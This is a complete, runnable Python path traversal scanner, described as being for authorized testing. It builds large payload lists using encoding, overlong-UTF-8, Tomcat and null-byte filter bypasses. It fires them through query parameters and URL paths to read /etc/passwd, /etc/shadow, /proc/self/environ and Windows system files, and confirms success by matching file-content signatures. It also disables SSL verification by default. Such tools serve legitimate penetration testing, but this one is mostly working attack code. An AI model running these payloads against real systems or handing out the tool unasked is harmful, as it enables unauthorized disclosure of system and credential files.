#!/usr/bin/env python3
"""
Path Traversal Vulnerability Tester
------------------------------------
Tests a web application URL for path traversal vulnerabilities.
For authorized security testing only.

Supports two attack surfaces:
  1. Query-parameter injection  e.g. ?file=../../../../etc/passwd
  2. URL path injection         e.g. http://site.com/../../../../etc/passwd

Usage:
    python path_traversal_tester.py -u <URL> [options]

Examples:
    # Auto-mode: tries both path and param injection
    python path_traversal_tester.py -u "http://example.com/files/report.pdf"

    # Query-param only
    python path_traversal_tester.py -u "http://example.com/page?file=test.txt" --param file

    # Path injection only
    python path_traversal_tester.py -u "http://example.com/app/view" --mode path

    # Full options
    python path_traversal_tester.py -u "http://example.com/page?file=test.txt" --depth 6 -o results.txt
"""

import argparse
import sys
import time
import threading
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[ERROR] 'requests' library not found. Install it with: pip install requests")
    sys.exit(1)


# ── Payloads ──────────────────────────────────────────────────────────────────

# Target files that indicate a successful traversal
UNIX_TARGETS = ["/etc/passwd", "/etc/shadow", "/etc/hosts", "/proc/self/environ"]
WIN_TARGETS  = ["windows/win.ini", "windows/system32/drivers/etc/hosts", "boot.ini"]

def build_payloads(depth: int = 8) -> list[str]:
    """Generate a comprehensive list of path traversal payloads."""
    payloads = []
    traversals = [
        "../",
        "..\\",
        "..\\/",
        "..%2F",          # URL-encoded /
        "..%5C",          # URL-encoded \
        "%2e%2e%2f",      # Double URL-encoded
        "%2e%2e/",
        "..%2f",
        "..%252f",        # Double-encoded %252f -> %2f -> /
        "..%c0%af",       # Overlong UTF-8 slash
        "..%c1%9c",       # Overlong UTF-8 backslash
        "....//",         # Filter bypass: strips one ../
        "....\\\\",
        "..../",
        "..;/",           # Tomcat-style bypass
    ]

    unix_files  = [f.lstrip("/") for f in UNIX_TARGETS]
    win_files   = WIN_TARGETS

    for step_count in range(1, depth + 1):
        for trav in traversals:
            prefix = trav * step_count
            for f in unix_files + win_files:
                payloads.append(prefix + f)
            # Absolute path variants
            for f in UNIX_TARGETS:
                payloads.append(f)
                payloads.append("%00" + f)  # Null-byte truncation

    # Deduplicate while preserving order
    seen = set()
    unique = []
    for p in payloads:
        if p not in seen:
            seen.add(p)
            unique.append(p)
    return unique


def build_path_payloads(depth: int = 8) -> list[str]:
    """
    Build payloads for direct URL-path injection, e.g.:
        http://site.com/../../../../etc/passwd
    Each payload is a self-contained path string prepended to the base host.
    """
    traversals = [
        "../",
        "..%2F",
        "%2e%2e/",
        "..%252f",
        "..%c0%af",
        "....//",
        "..;/",
    ]

    targets = [f.lstrip("/") for f in UNIX_TARGETS] + WIN_TARGETS

    payloads = []
    for step_count in range(1, depth + 1):
        for trav in traversals:
            prefix = trav * step_count
            for t in targets:
                payloads.append(prefix + t)

    # Also try absolute paths directly after the host
    for t in UNIX_TARGETS:
        payloads.append(t.lstrip("/"))
        payloads.append(t)

    seen = set()
    unique = []
    for p in payloads:
        if p not in seen:
            seen.add(p)
            unique.append(p)
    return unique


# ── Detection helpers ─────────────────────────────────────────────────────────

UNIX_SIGNATURES = [
    "root:x:",          # /etc/passwd
    "root:!:",          # some /etc/shadow formats
    "127.0.0.1",        # /etc/hosts
    "localhost",        # /etc/hosts
    "PATH=",            # /proc/self/environ
    "HOME=/root",
    "bin/bash",         # /etc/passwd shell field
    "bin/sh",
    "daemon:x:",
    "nobody:x:",
]

WIN_SIGNATURES = [
    "[fonts]",          # win.ini
    "[extensions]",     # win.ini
    "[mci extensions]",
    "for 16-bit app support",
    "[drivers]",
    "# copyright",      # hosts file (lowercased for comparison)
    "localhost",
    "[boot loader]",    # boot.ini
    "multi(0)disk(0)",  # boot.ini ARC path
]

ALL_SIGNATURES = UNIX_SIGNATURES + WIN_SIGNATURES

# ── Error signatures that reveal path handling internals ──────────────────────
# These don't confirm file read, but leak that traversal was processed —
# flag as POTENTIAL rather than CONFIRMED.
ERROR_SIGNATURES = [
    # Generic file-not-found / permission errors
    "no such file or directory",
    "failed to open stream",
    "permission denied",
    "access is denied",
    "cannot find the file",
    "file not found",
    "invalid file",
    # Stack traces / framework errors leaking absolute paths
    "in /var/www",
    "in /home/",
    "in /usr/",
    "in c:\\",
    "in d:\\",
    "stack trace",
    "at java.",
    "at org.apache",
    "traceback (most recent call last)",  # Python
    "system.io.filenotfoundexception",    # .NET
    "java.io.filenotfoundexception",
    "warning: include(",                  # PHP include errors
    "warning: require(",
    "failed opening required",
    "open_basedir restriction",
    # IIS / ASP errors
    "server error in '/' application",
    "http 500",
]


class DetectionResult:
    """Holds the outcome of analysing a single response."""

    CONFIRMED  = "CONFIRMED"   # file content signature matched
    POTENTIAL  = "POTENTIAL"   # heuristic hit (length / status / error leak)
    CLEAN      = "CLEAN"

    def __init__(self):
        self.verdict   : str       = self.CLEAN
        self.reasons   : list[str] = []
        self.confidence: int       = 0   # 0-100

    def add(self, reason: str, weight: int):
        self.reasons.append(reason)
        self.confidence = min(100, self.confidence + weight)

    def finalise(self):
        if self.confidence >= 80:
            self.verdict = self.CONFIRMED
        elif self.confidence >= 30:
            self.verdict = self.POTENTIAL

    def __bool__(self):
        return self.verdict != self.CLEAN

    def short(self) -> str:
        return f"[{self.verdict}] {'; '.join(self.reasons)}"


def analyze_response(
    resp: requests.Response,
    baseline_len: int | None,
    baseline_status: int | None,
) -> DetectionResult:
    """
    Multi-heuristic response analyser.

    Heuristic 1 — Content signature match  (weight 80 → CONFIRMED on its own)
    Heuristic 2 — Response length anomaly  (weight 40)
    Heuristic 3 — Status-code anomaly      (weight 35)
    Heuristic 4 — Error / path-leak string (weight 30)
    """
    result = DetectionResult()
    body   = resp.content          # raw bytes — consistent with Burp's byte count
    text   = resp.text
    lower  = text.lower()
    enc    = resp.headers.get("Content-Encoding", "none")

    # ── H1: Content signatures ────────────────────────────────────────────────
    for sig in ALL_SIGNATURES:
        if sig.lower() in lower:
            result.add(f"content signature matched: '{sig}'", 80)
            break   # one confirmed sig is enough

    # ── H2: Response length anomaly ───────────────────────────────────────────
    if baseline_len is not None and baseline_len > 0:
        ratio = len(body) / baseline_len
        if ratio > 2.5:
            result.add(
                f"response size {len(body)} bytes is {ratio:.1f}× larger than baseline "
                f"({baseline_len} bytes, encoding={enc})",
                40,
            )
        elif ratio < 0.3 and len(body) > 0:
            result.add(
                f"response size {len(body)} bytes is only {ratio:.1f}× of baseline "
                f"({baseline_len} bytes, encoding={enc})",
                20,
            )

    # ── H3: HTTP status anomaly ───────────────────────────────────────────────
    if baseline_status is not None:
        status = resp.status_code
        # A traversal payload returning 200 when baseline is 4xx/5xx is suspicious
        if baseline_status >= 400 and status == 200:
            result.add(
                f"unexpected 200 (baseline was {baseline_status})",
                35,
            )
        # Baseline was 200 but traversal returns 200 with very different content
        # (length anomaly will catch that separately)
        # A 500 on a traversal payload often means the server tried but crashed
        if status == 500 and baseline_status != 500:
            result.add(
                f"server returned 500 on traversal payload (possible processing error)",
                20,
            )

    # ── H4: Error / path-leak strings ────────────────────────────────────────
    for err in ERROR_SIGNATURES:
        if err in lower:
            result.add(f"error/path leak: '{err}'", 30)
            break   # one error hit is enough for this heuristic

    result.finalise()
    return result


# ── Core tester ───────────────────────────────────────────────────────────────

class PathTraversalTester:
    MODES = ("auto", "param", "path")

    def __init__(
        self,
        target_url: str,
        param: str | None = None,
        mode: str = "auto",
        depth: int = 8,
        delay: float = 0.0,
        timeout: int = 10,
        threads: int = 1,
        verify_ssl: bool = False,
        proxy: str | None = None,
        cookies: dict | None = None,
        headers: dict | None = None,
        verbose: bool = False,
    ):
        self.target_url  = target_url
        self.param       = param
        self.mode        = mode
        self.depth       = depth
        self.delay       = delay
        self.timeout     = timeout
        self.threads     = threads
        self.verify_ssl  = verify_ssl
        self.verbose     = verbose
        self.findings: list[dict] = []
        self._lock       = threading.Lock()   # guards self.findings + stdout

        self.session = requests.Session()
        self.session.headers.update({"User-Agent": "SecurityTester/1.0 (authorized)"})
        if headers:
            self.session.headers.update(headers)
        if cookies:
            self.session.cookies.update(cookies)
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

    # ── URL helpers ───────────────────────────────────────────────────────────

    def _parse_url(self) -> tuple[str, dict]:
        """Return (base_url, params_dict)."""
        parsed = urllib.parse.urlparse(self.target_url)
        params = dict(urllib.parse.parse_qsl(parsed.query))
        base   = urllib.parse.urlunparse(parsed._replace(query=""))
        return base, params

    def _detect_params(self) -> list[str]:
        """Return parameter names likely to accept file paths."""
        _, params = self._parse_url()
        if not params:
            return []
        suspicious = {"file", "path", "page", "doc", "document", "template",
                      "include", "load", "read", "view", "name", "filename",
                      "folder", "dir", "directory", "resource", "src", "source",
                      "url", "location", "target", "img", "image", "show"}
        hits = [p for p in params if p.lower() in suspicious]
        return hits if hits else list(params.keys())

    # ── Request helpers ───────────────────────────────────────────────────────

    def _get_baseline(self, url: str, params: dict | None = None) -> tuple[int | None, int | None]:
        """Return (baseline_length, baseline_status) for anomaly comparison."""
        try:
            r = self.session.get(
                url, params=params or {},
                timeout=self.timeout, verify=self.verify_ssl,
                allow_redirects=True,
            )
            encoding = r.headers.get("Content-Encoding", "none")
            length   = len(r.content)   # raw bytes, consistent with Burp
            if self.verbose:
                print(f"  [baseline] {r.status_code}  {length} bytes  "
                      f"encoding={encoding}  url={r.url}")
            return length, r.status_code
        except Exception as exc:
            print(f"  [!] Baseline request failed: {exc}")
            return None, None

    def _test_payload(
        self,
        base_url: str,
        params: dict,
        param_name: str,
        payload: str,
        baseline_len: int | None,
        baseline_status: int | None,
    ) -> tuple[requests.Response | None, DetectionResult]:
        test_params = params.copy()
        test_params[param_name] = payload
        try:
            resp = self.session.get(
                base_url, params=test_params,
                timeout=self.timeout, verify=self.verify_ssl,
                allow_redirects=True,
            )
            return resp, analyze_response(resp, baseline_len, baseline_status)
        except requests.exceptions.Timeout:
            if self.verbose:
                print(f"  [T] Timeout for payload: {payload[:60]}")
        except Exception as exc:
            if self.verbose:
                print(f"  [E] Error ({exc}) for payload: {payload[:60]}")
        return None, DetectionResult()

    def _test_path_payload(
        self,
        parsed: urllib.parse.ParseResult,
        payload: str,
        baseline_len: int | None,
        baseline_status: int | None,
    ) -> tuple[requests.Response | None, DetectionResult, str]:
        # Build one URL per path segment boundary, e.g. for
        #   /MedHistoryMessageManager/compose
        # we try:
        #   /MedHistoryMessageManager/compose/<payload>   (full path)
        #   /MedHistoryMessageManager/<payload>           (drop last segment)
        #   /<payload>                                    (drop all segments)
        # This ensures traversal is attempted from every logical mount point
        # without ever discarding the host or misrepresenting the URL.
        base_path = parsed.path.rstrip("/")
        segments  = [s for s in base_path.split("/") if s]

        seen_paths = []
        # Full path first, then progressively shorter
        for i in range(len(segments), -1, -1):
            prefix = "/" + "/".join(segments[:i]) if i > 0 else ""
            seen_paths.append(prefix + "/" + payload)

        urls_to_try = [
            urllib.parse.urlunparse(parsed._replace(path=p, query=""))
            for p in seen_paths
        ]

        for url in urls_to_try:
            try:
                resp = self.session.get(
                    url, timeout=self.timeout,
                    verify=self.verify_ssl, allow_redirects=True,
                )
                result = analyze_response(resp, baseline_len, baseline_status)
                if result:
                    return resp, result, url
            except requests.exceptions.Timeout:
                if self.verbose:
                    print(f"  [T] Timeout: {url[:80]}")
            except Exception as exc:
                if self.verbose:
                    print(f"  [E] {exc}: {url[:80]}")
        return None, DetectionResult(), ""

    # ── Main test loop ────────────────────────────────────────────────────────

    def run(self) -> list[dict]:
        print("=" * 65)
        print("  Path Traversal Vulnerability Tester")
        print(f"  Target : {self.target_url}")
        print(f"  Mode   : {self.mode}")
        print(f"  Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("=" * 65)
        print()

        parsed           = urllib.parse.urlparse(self.target_url)
        base_url, params = self._parse_url()

        run_param = self.mode in ("auto", "param")
        run_path  = self.mode in ("auto", "path")

        # ── Path-based injection ──────────────────────────────────────────────
        if run_path:
            path_payloads = build_path_payloads(self.depth)
            print(f"[>] URL path injection")
            print(f"    Payloads : {len(path_payloads)}")

            bl_len, bl_status = self._get_baseline(
                urllib.parse.urlunparse(parsed._replace(query=""))
            )
            print(f"    Baseline : status={bl_status}  length={bl_len}")
            print(f"    Threads  : {self.threads}")
            print("-" * 50)

            stop_event = threading.Event()

            def _run_path(payload: str):
                if stop_event.is_set():
                    return
                if self.delay:
                    time.sleep(self.delay)
                resp, result, used_url = self._test_path_payload(
                    parsed, payload, bl_len, bl_status
                )
                if resp is not None and result:
                    finding = {
                        "mode"      : "path",
                        "param"     : "(url path)",
                        "payload"   : payload,
                        "status"    : resp.status_code,
                        "length"    : len(resp.content),
                        "verdict"   : result.verdict,
                        "confidence": result.confidence,
                        "reasons"   : result.reasons,
                        "url"       : used_url,
                    }
                    with self._lock:
                        self.findings.append(finding)
                        tag = f"[{result.verdict}]"
                        print(f"\n  {tag} URL path injection  (confidence: {result.confidence}%)")
                        print(f"    Payload   : {payload}")
                        for r in result.reasons:
                            print(f"    Detection : {r}")
                        print(f"    Status    : {resp.status_code}  |  {len(resp.content)} bytes")
                        print(f"    URL       : {used_url}\n")
                        if result.verdict == DetectionResult.CONFIRMED:
                            stop_event.set()
                elif self.verbose:
                    with self._lock:
                        print(f"  [ ] {payload[:70]}")

            with ThreadPoolExecutor(max_workers=self.threads) as ex:
                futures = {ex.submit(_run_path, p): p for p in path_payloads}
                for fut in as_completed(futures):
                    try:
                        fut.result()
                    except Exception as exc:
                        with self._lock:
                            print(f"  [!] Worker error: {exc}")

            found_path = any(f["mode"] == "path" for f in self.findings)
            if not found_path:
                print("  [-] No path-based traversal detected\n")

        # ── Query-parameter injection ─────────────────────────────────────────
        if run_param:
            if self.param:
                test_param_names = [self.param]
                if self.param not in params:
                    params[self.param] = "test"
            else:
                test_param_names = self._detect_params()

            if not test_param_names:
                if self.mode == "param":
                    print("[!] No query parameters found. Use --param NAME to specify one.")
                elif self.mode == "auto":
                    print("[*] No query parameters detected — skipping param injection.\n")
            else:
                param_payloads = build_payloads(self.depth)
                print(f"[>] Query-parameter injection")
                print(f"    Parameters: {', '.join(test_param_names)}")
                print(f"    Payloads  : {len(param_payloads)}")
                print(f"    Threads   : {self.threads}")
                print("-" * 50)

                for param_name in test_param_names:
                    bl_len, bl_status = self._get_baseline(base_url, params)
                    print(f"\n  [param] '{param_name}'  baseline: status={bl_status}  length={bl_len}")

                    stop_event = threading.Event()

                    def _run_param(payload: str, _pname: str = param_name,
                                   _bl_len: int | None = bl_len,
                                   _bl_status: int | None = bl_status):
                        if stop_event.is_set():
                            return
                        if self.delay:
                            time.sleep(self.delay)
                        resp, result = self._test_payload(
                            base_url, params, _pname, payload, _bl_len, _bl_status
                        )
                        if resp is None:
                            return
                        if result:
                            finding = {
                                "mode"      : "param",
                                "param"     : _pname,
                                "payload"   : payload,
                                "status"    : resp.status_code,
                                "length"    : len(resp.content),
                                "verdict"   : result.verdict,
                                "confidence": result.confidence,
                                "reasons"   : result.reasons,
                                "url"       : str(resp.url),
                            }
                            with self._lock:
                                self.findings.append(finding)
                                tag = f"[{result.verdict}]"
                                print(f"\n  {tag} param='{_pname}'  (confidence: {result.confidence}%)")
                                print(f"    Payload   : {payload}")
                                for r in result.reasons:
                                    print(f"    Detection : {r}")
                                print(f"    Status    : {resp.status_code}  |  {len(resp.content)} bytes")
                                print(f"    URL       : {resp.url}\n")
                                if result.verdict == DetectionResult.CONFIRMED:
                                    stop_event.set()
                        elif self.verbose:
                            with self._lock:
                                print(f"    [ ] {payload[:70]}")

                    with ThreadPoolExecutor(max_workers=self.threads) as ex:
                        futures = {ex.submit(_run_param, p): p for p in param_payloads}
                        for fut in as_completed(futures):
                            try:
                                fut.result()
                            except Exception as exc:
                                with self._lock:
                                    print(f"  [!] Worker error: {exc}")

                    found_param = any(f["param"] == param_name for f in self.findings)
                    if not found_param:
                        print(f"  [-] No traversal detected for '{param_name}'\n")

        self._print_summary()
        return self.findings

    # ── Summary ───────────────────────────────────────────────────────────────

    def _print_summary(self):
        print("=" * 65)
        print("  SUMMARY")
        print("=" * 65)
        if self.findings:
            confirmed  = [f for f in self.findings if f["verdict"] == DetectionResult.CONFIRMED]
            potentials = [f for f in self.findings if f["verdict"] == DetectionResult.POTENTIAL]
            if confirmed:
                print(f"  [!] {len(confirmed)} CONFIRMED finding(s):\n")
                for f in confirmed:
                    print(f"    • [{f['mode']}] {f['param']}  confidence={f['confidence']}%")
                    print(f"      {f['url']}")
            if potentials:
                print(f"\n  [?] {len(potentials)} POTENTIAL finding(s) (needs manual review):\n")
                for f in potentials:
                    print(f"    • [{f['mode']}] {f['param']}  confidence={f['confidence']}%")
                    for r in f["reasons"]:
                        print(f"      - {r}")
                    print(f"      {f['url']}")
        else:
            print("  [+] No path traversal vulnerabilities detected.")
        print()

    def save_report(self, path: str):
        lines = [
            "Path Traversal Tester — Report",
            f"Target : {self.target_url}",
            f"Mode   : {self.mode}",
            f"Date   : {datetime.now().isoformat()}",
            "=" * 65,
        ]
        if self.findings:
            for f in self.findings:
                lines += [
                    f"\n[{f['verdict']}] mode={f['mode']}  param='{f['param']}'  confidence={f['confidence']}%",
                    f"  Payload   : {f['payload']}",
                    f"  Status    : {f['status']}  |  Length: {f['length']}",
                ]
                for r in f["reasons"]:
                    lines.append(f"  Detection : {r}")
                lines.append(f"  URL       : {f['url']}")
        else:
            lines.append("\nNo vulnerabilities found.")

        with open(path, "w") as fh:
            fh.write("\n".join(lines) + "\n")
        print(f"[*] Report saved to: {path}")


# ── Cookie / header helpers ───────────────────────────────────────────────────

def parse_cookies(cookie_strings: list[str]) -> dict:
    """
    Parse one or more cookie strings into a dict.
    Accepts two formats:
      --cookie "session=abc123"
      --cookie "session=abc123; csrf=xyz"   (semicolon-separated, browser style)
    Multiple --cookie flags are all merged together.
    """
    result = {}
    for s in cookie_strings:
        for part in s.split(";"):
            part = part.strip()
            if "=" in part:
                k, _, v = part.partition("=")
                result[k.strip()] = v.strip()
            elif part:
                result[part] = ""   # flag-style cookie with no value
    return result


def parse_headers(header_strings: list[str]) -> dict:
    """
    Parse one or more 'Name: Value' header strings into a dict.
    e.g. --header "Authorization: Bearer eyJ..." --header "X-Custom: foo"
    """
    result = {}
    for s in header_strings:
        if ":" in s:
            k, _, v = s.partition(":")
            result[k.strip()] = v.strip()
        else:
            print(f"[!] Ignoring malformed header (expected 'Name: Value'): {s}")
    return result


def diagnose_baseline(url: str, cookies: dict | None, headers: dict | None,
                      verify_ssl: bool, proxy: str | None, timeout: int):
    """
    Fire a single request and print every measurement that could explain
    a discrepancy between this tool and Burp Suite.
    """
    import gzip, zlib

    session = requests.Session()
    session.headers.update({"User-Agent": "SecurityTester/1.0 (authorized)"})
    # Ask the server NOT to compress so we see the raw body size
    session.headers.update({"Accept-Encoding": "identity"})
    if headers:
        session.headers.update(headers)
    if cookies:
        session.cookies.update(cookies)
    if proxy:
        session.proxies = {"http": proxy, "https": proxy}

    print("=" * 65)
    print("  Baseline Diagnostic")
    print(f"  URL: {url}")
    print("=" * 65)

    try:
        resp = session.get(url, timeout=timeout, verify=verify_ssl,
                           allow_redirects=True)
    except Exception as exc:
        print(f"[!] Request failed: {exc}")
        return

    print(f"\n── Request sent to ──────────────────────────────────────────")
    print(f"  Final URL (after redirects) : {resp.url}")
    print(f"  Request headers sent        :")
    for k, v in resp.request.headers.items():
        print(f"    {k}: {v}")

    print(f"\n── Response ─────────────────────────────────────────────────")
    print(f"  Status                      : {resp.status_code}")
    print(f"  Content-Encoding header     : {resp.headers.get('Content-Encoding', '(none)')}")
    print(f"  Content-Type header         : {resp.headers.get('Content-Type', '(none)')}")
    print(f"  Transfer-Encoding header    : {resp.headers.get('Transfer-Encoding', '(none)')}")
    print(f"  Content-Length header       : {resp.headers.get('Content-Length', '(none — chunked or dynamic)')}")

    print(f"\n── Body size measurements ───────────────────────────────────")
    print(f"  len(resp.content)           : {len(resp.content)} bytes  ← decompressed body bytes (what this tool uses)")
    print(f"  len(resp.text)              : {len(resp.text)} chars   ← decoded unicode characters")

    # Show what Burp would typically report
    raw_header_block = "\r\n".join(f"{k}: {v}" for k, v in resp.headers.items())
    header_bytes = len(("HTTP/1.1 " + str(resp.status_code) + "\r\n" +
                         raw_header_block + "\r\n\r\n").encode())
    print(f"  Approx. response header size: {header_bytes} bytes")
    print(f"  Approx. total (hdrs+body)   : {header_bytes + len(resp.content)} bytes")
    print(f"\n  NOTE: Burp 'Response' tab body pane  → compare with len(resp.content)")
    print(f"        Burp 'Response' tab byte count  → compare with approx. total above")

    if resp.history:
        print(f"\n── Redirect chain ───────────────────────────────────────────")
        for i, r in enumerate(resp.history, 1):
            print(f"  {i}. {r.status_code} → {r.headers.get('Location', '?')}")
        print(f"  Final: {resp.status_code} {resp.url}")

    print(f"\n── Dynamic content check ────────────────────────────────────")
    resp2 = session.get(url, timeout=timeout, verify=verify_ssl,
                        allow_redirects=True)
    if len(resp.content) != len(resp2.content):
        print(f"  [!] DYNAMIC CONTENT DETECTED")
        print(f"      Request 1: {len(resp.content)} bytes")
        print(f"      Request 2: {len(resp2.content)} bytes")
        print(f"      Length anomaly detection will be unreliable for this URL.")
    else:
        print(f"  [+] Stable — both requests returned {len(resp.content)} bytes")

    print()


# ── CLI ───────────────────────────────────────────────────────────────────────

def parse_args():
    parser = argparse.ArgumentParser(
        description="Test a web application for path traversal vulnerabilities.",
        epilog="Use only on applications you are authorized to test.",
    )
    parser.add_argument("-u", "--url",       required=True, help="Target URL")
    parser.add_argument("-p", "--param",     default=None,  help="Query parameter to inject (auto-detected if omitted)")
    parser.add_argument("-m", "--mode",      default="auto", choices=["auto", "param", "path"],
                        help="Attack surface: auto (default), param, or path")
    parser.add_argument("-d", "--depth",     type=int, default=8, help="Max traversal depth (default: 8)")
    parser.add_argument("-t", "--threads",   type=int, default=1,
                        help="Number of parallel threads (default: 1, recommended: 5-20)")
    parser.add_argument("-c", "--cookie",    action="append", default=[], metavar="NAME=VALUE",
                        help="Cookie to include (repeatable). Accepts 'name=value' or browser-copied "
                             "'name=val; name2=val2' strings. e.g. -c 'session=abc' -c 'csrf=xyz'")
    parser.add_argument("-H", "--header",    action="append", default=[], metavar="Name: Value",
                        help="Extra request header (repeatable). e.g. -H 'Authorization: Bearer TOKEN'")
    parser.add_argument("--delay",           type=float, default=0.0, help="Delay between requests per thread, in seconds")
    parser.add_argument("--timeout",         type=int, default=10, help="Request timeout in seconds (default: 10)")
    parser.add_argument("--no-verify-ssl",   action="store_true", help="Disable SSL certificate verification")
    parser.add_argument("--proxy",           default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    parser.add_argument("-o", "--output",    default=None, help="Save report to file")
    parser.add_argument("-v", "--verbose",   action="store_true", help="Show every payload tested")
    parser.add_argument("--diagnose",        action="store_true",
                        help="Fire a single baseline request and print all size/encoding measurements "
                             "to explain discrepancies with Burp Suite, then exit.")
    return parser.parse_args()


def main():
    args = parse_args()

    cookies = parse_cookies(args.cookie) if args.cookie else None
    headers = parse_headers(args.header) if args.header else None

    if cookies:
        print(f"[*] Cookies loaded  : {', '.join(cookies.keys())}")
    if headers:
        print(f"[*] Headers loaded  : {', '.join(headers.keys())}")

    if args.diagnose:
        diagnose_baseline(
            url        = args.url,
            cookies    = cookies,
            headers    = headers,
            verify_ssl = not args.no_verify_ssl,
            proxy      = args.proxy,
            timeout    = args.timeout,
        )
        return

    tester = PathTraversalTester(
        target_url  = args.url,
        param       = args.param,
        mode        = args.mode,
        depth       = args.depth,
        delay       = args.delay,
        timeout     = args.timeout,
        threads     = args.threads,
        verify_ssl  = not args.no_verify_ssl,
        proxy       = args.proxy,
        cookies     = cookies,
        headers     = headers,
        verbose     = args.verbose,
    )

    tester.run()

    if args.output:
        tester.save_report(args.output)


if __name__ == "__main__":
    main()
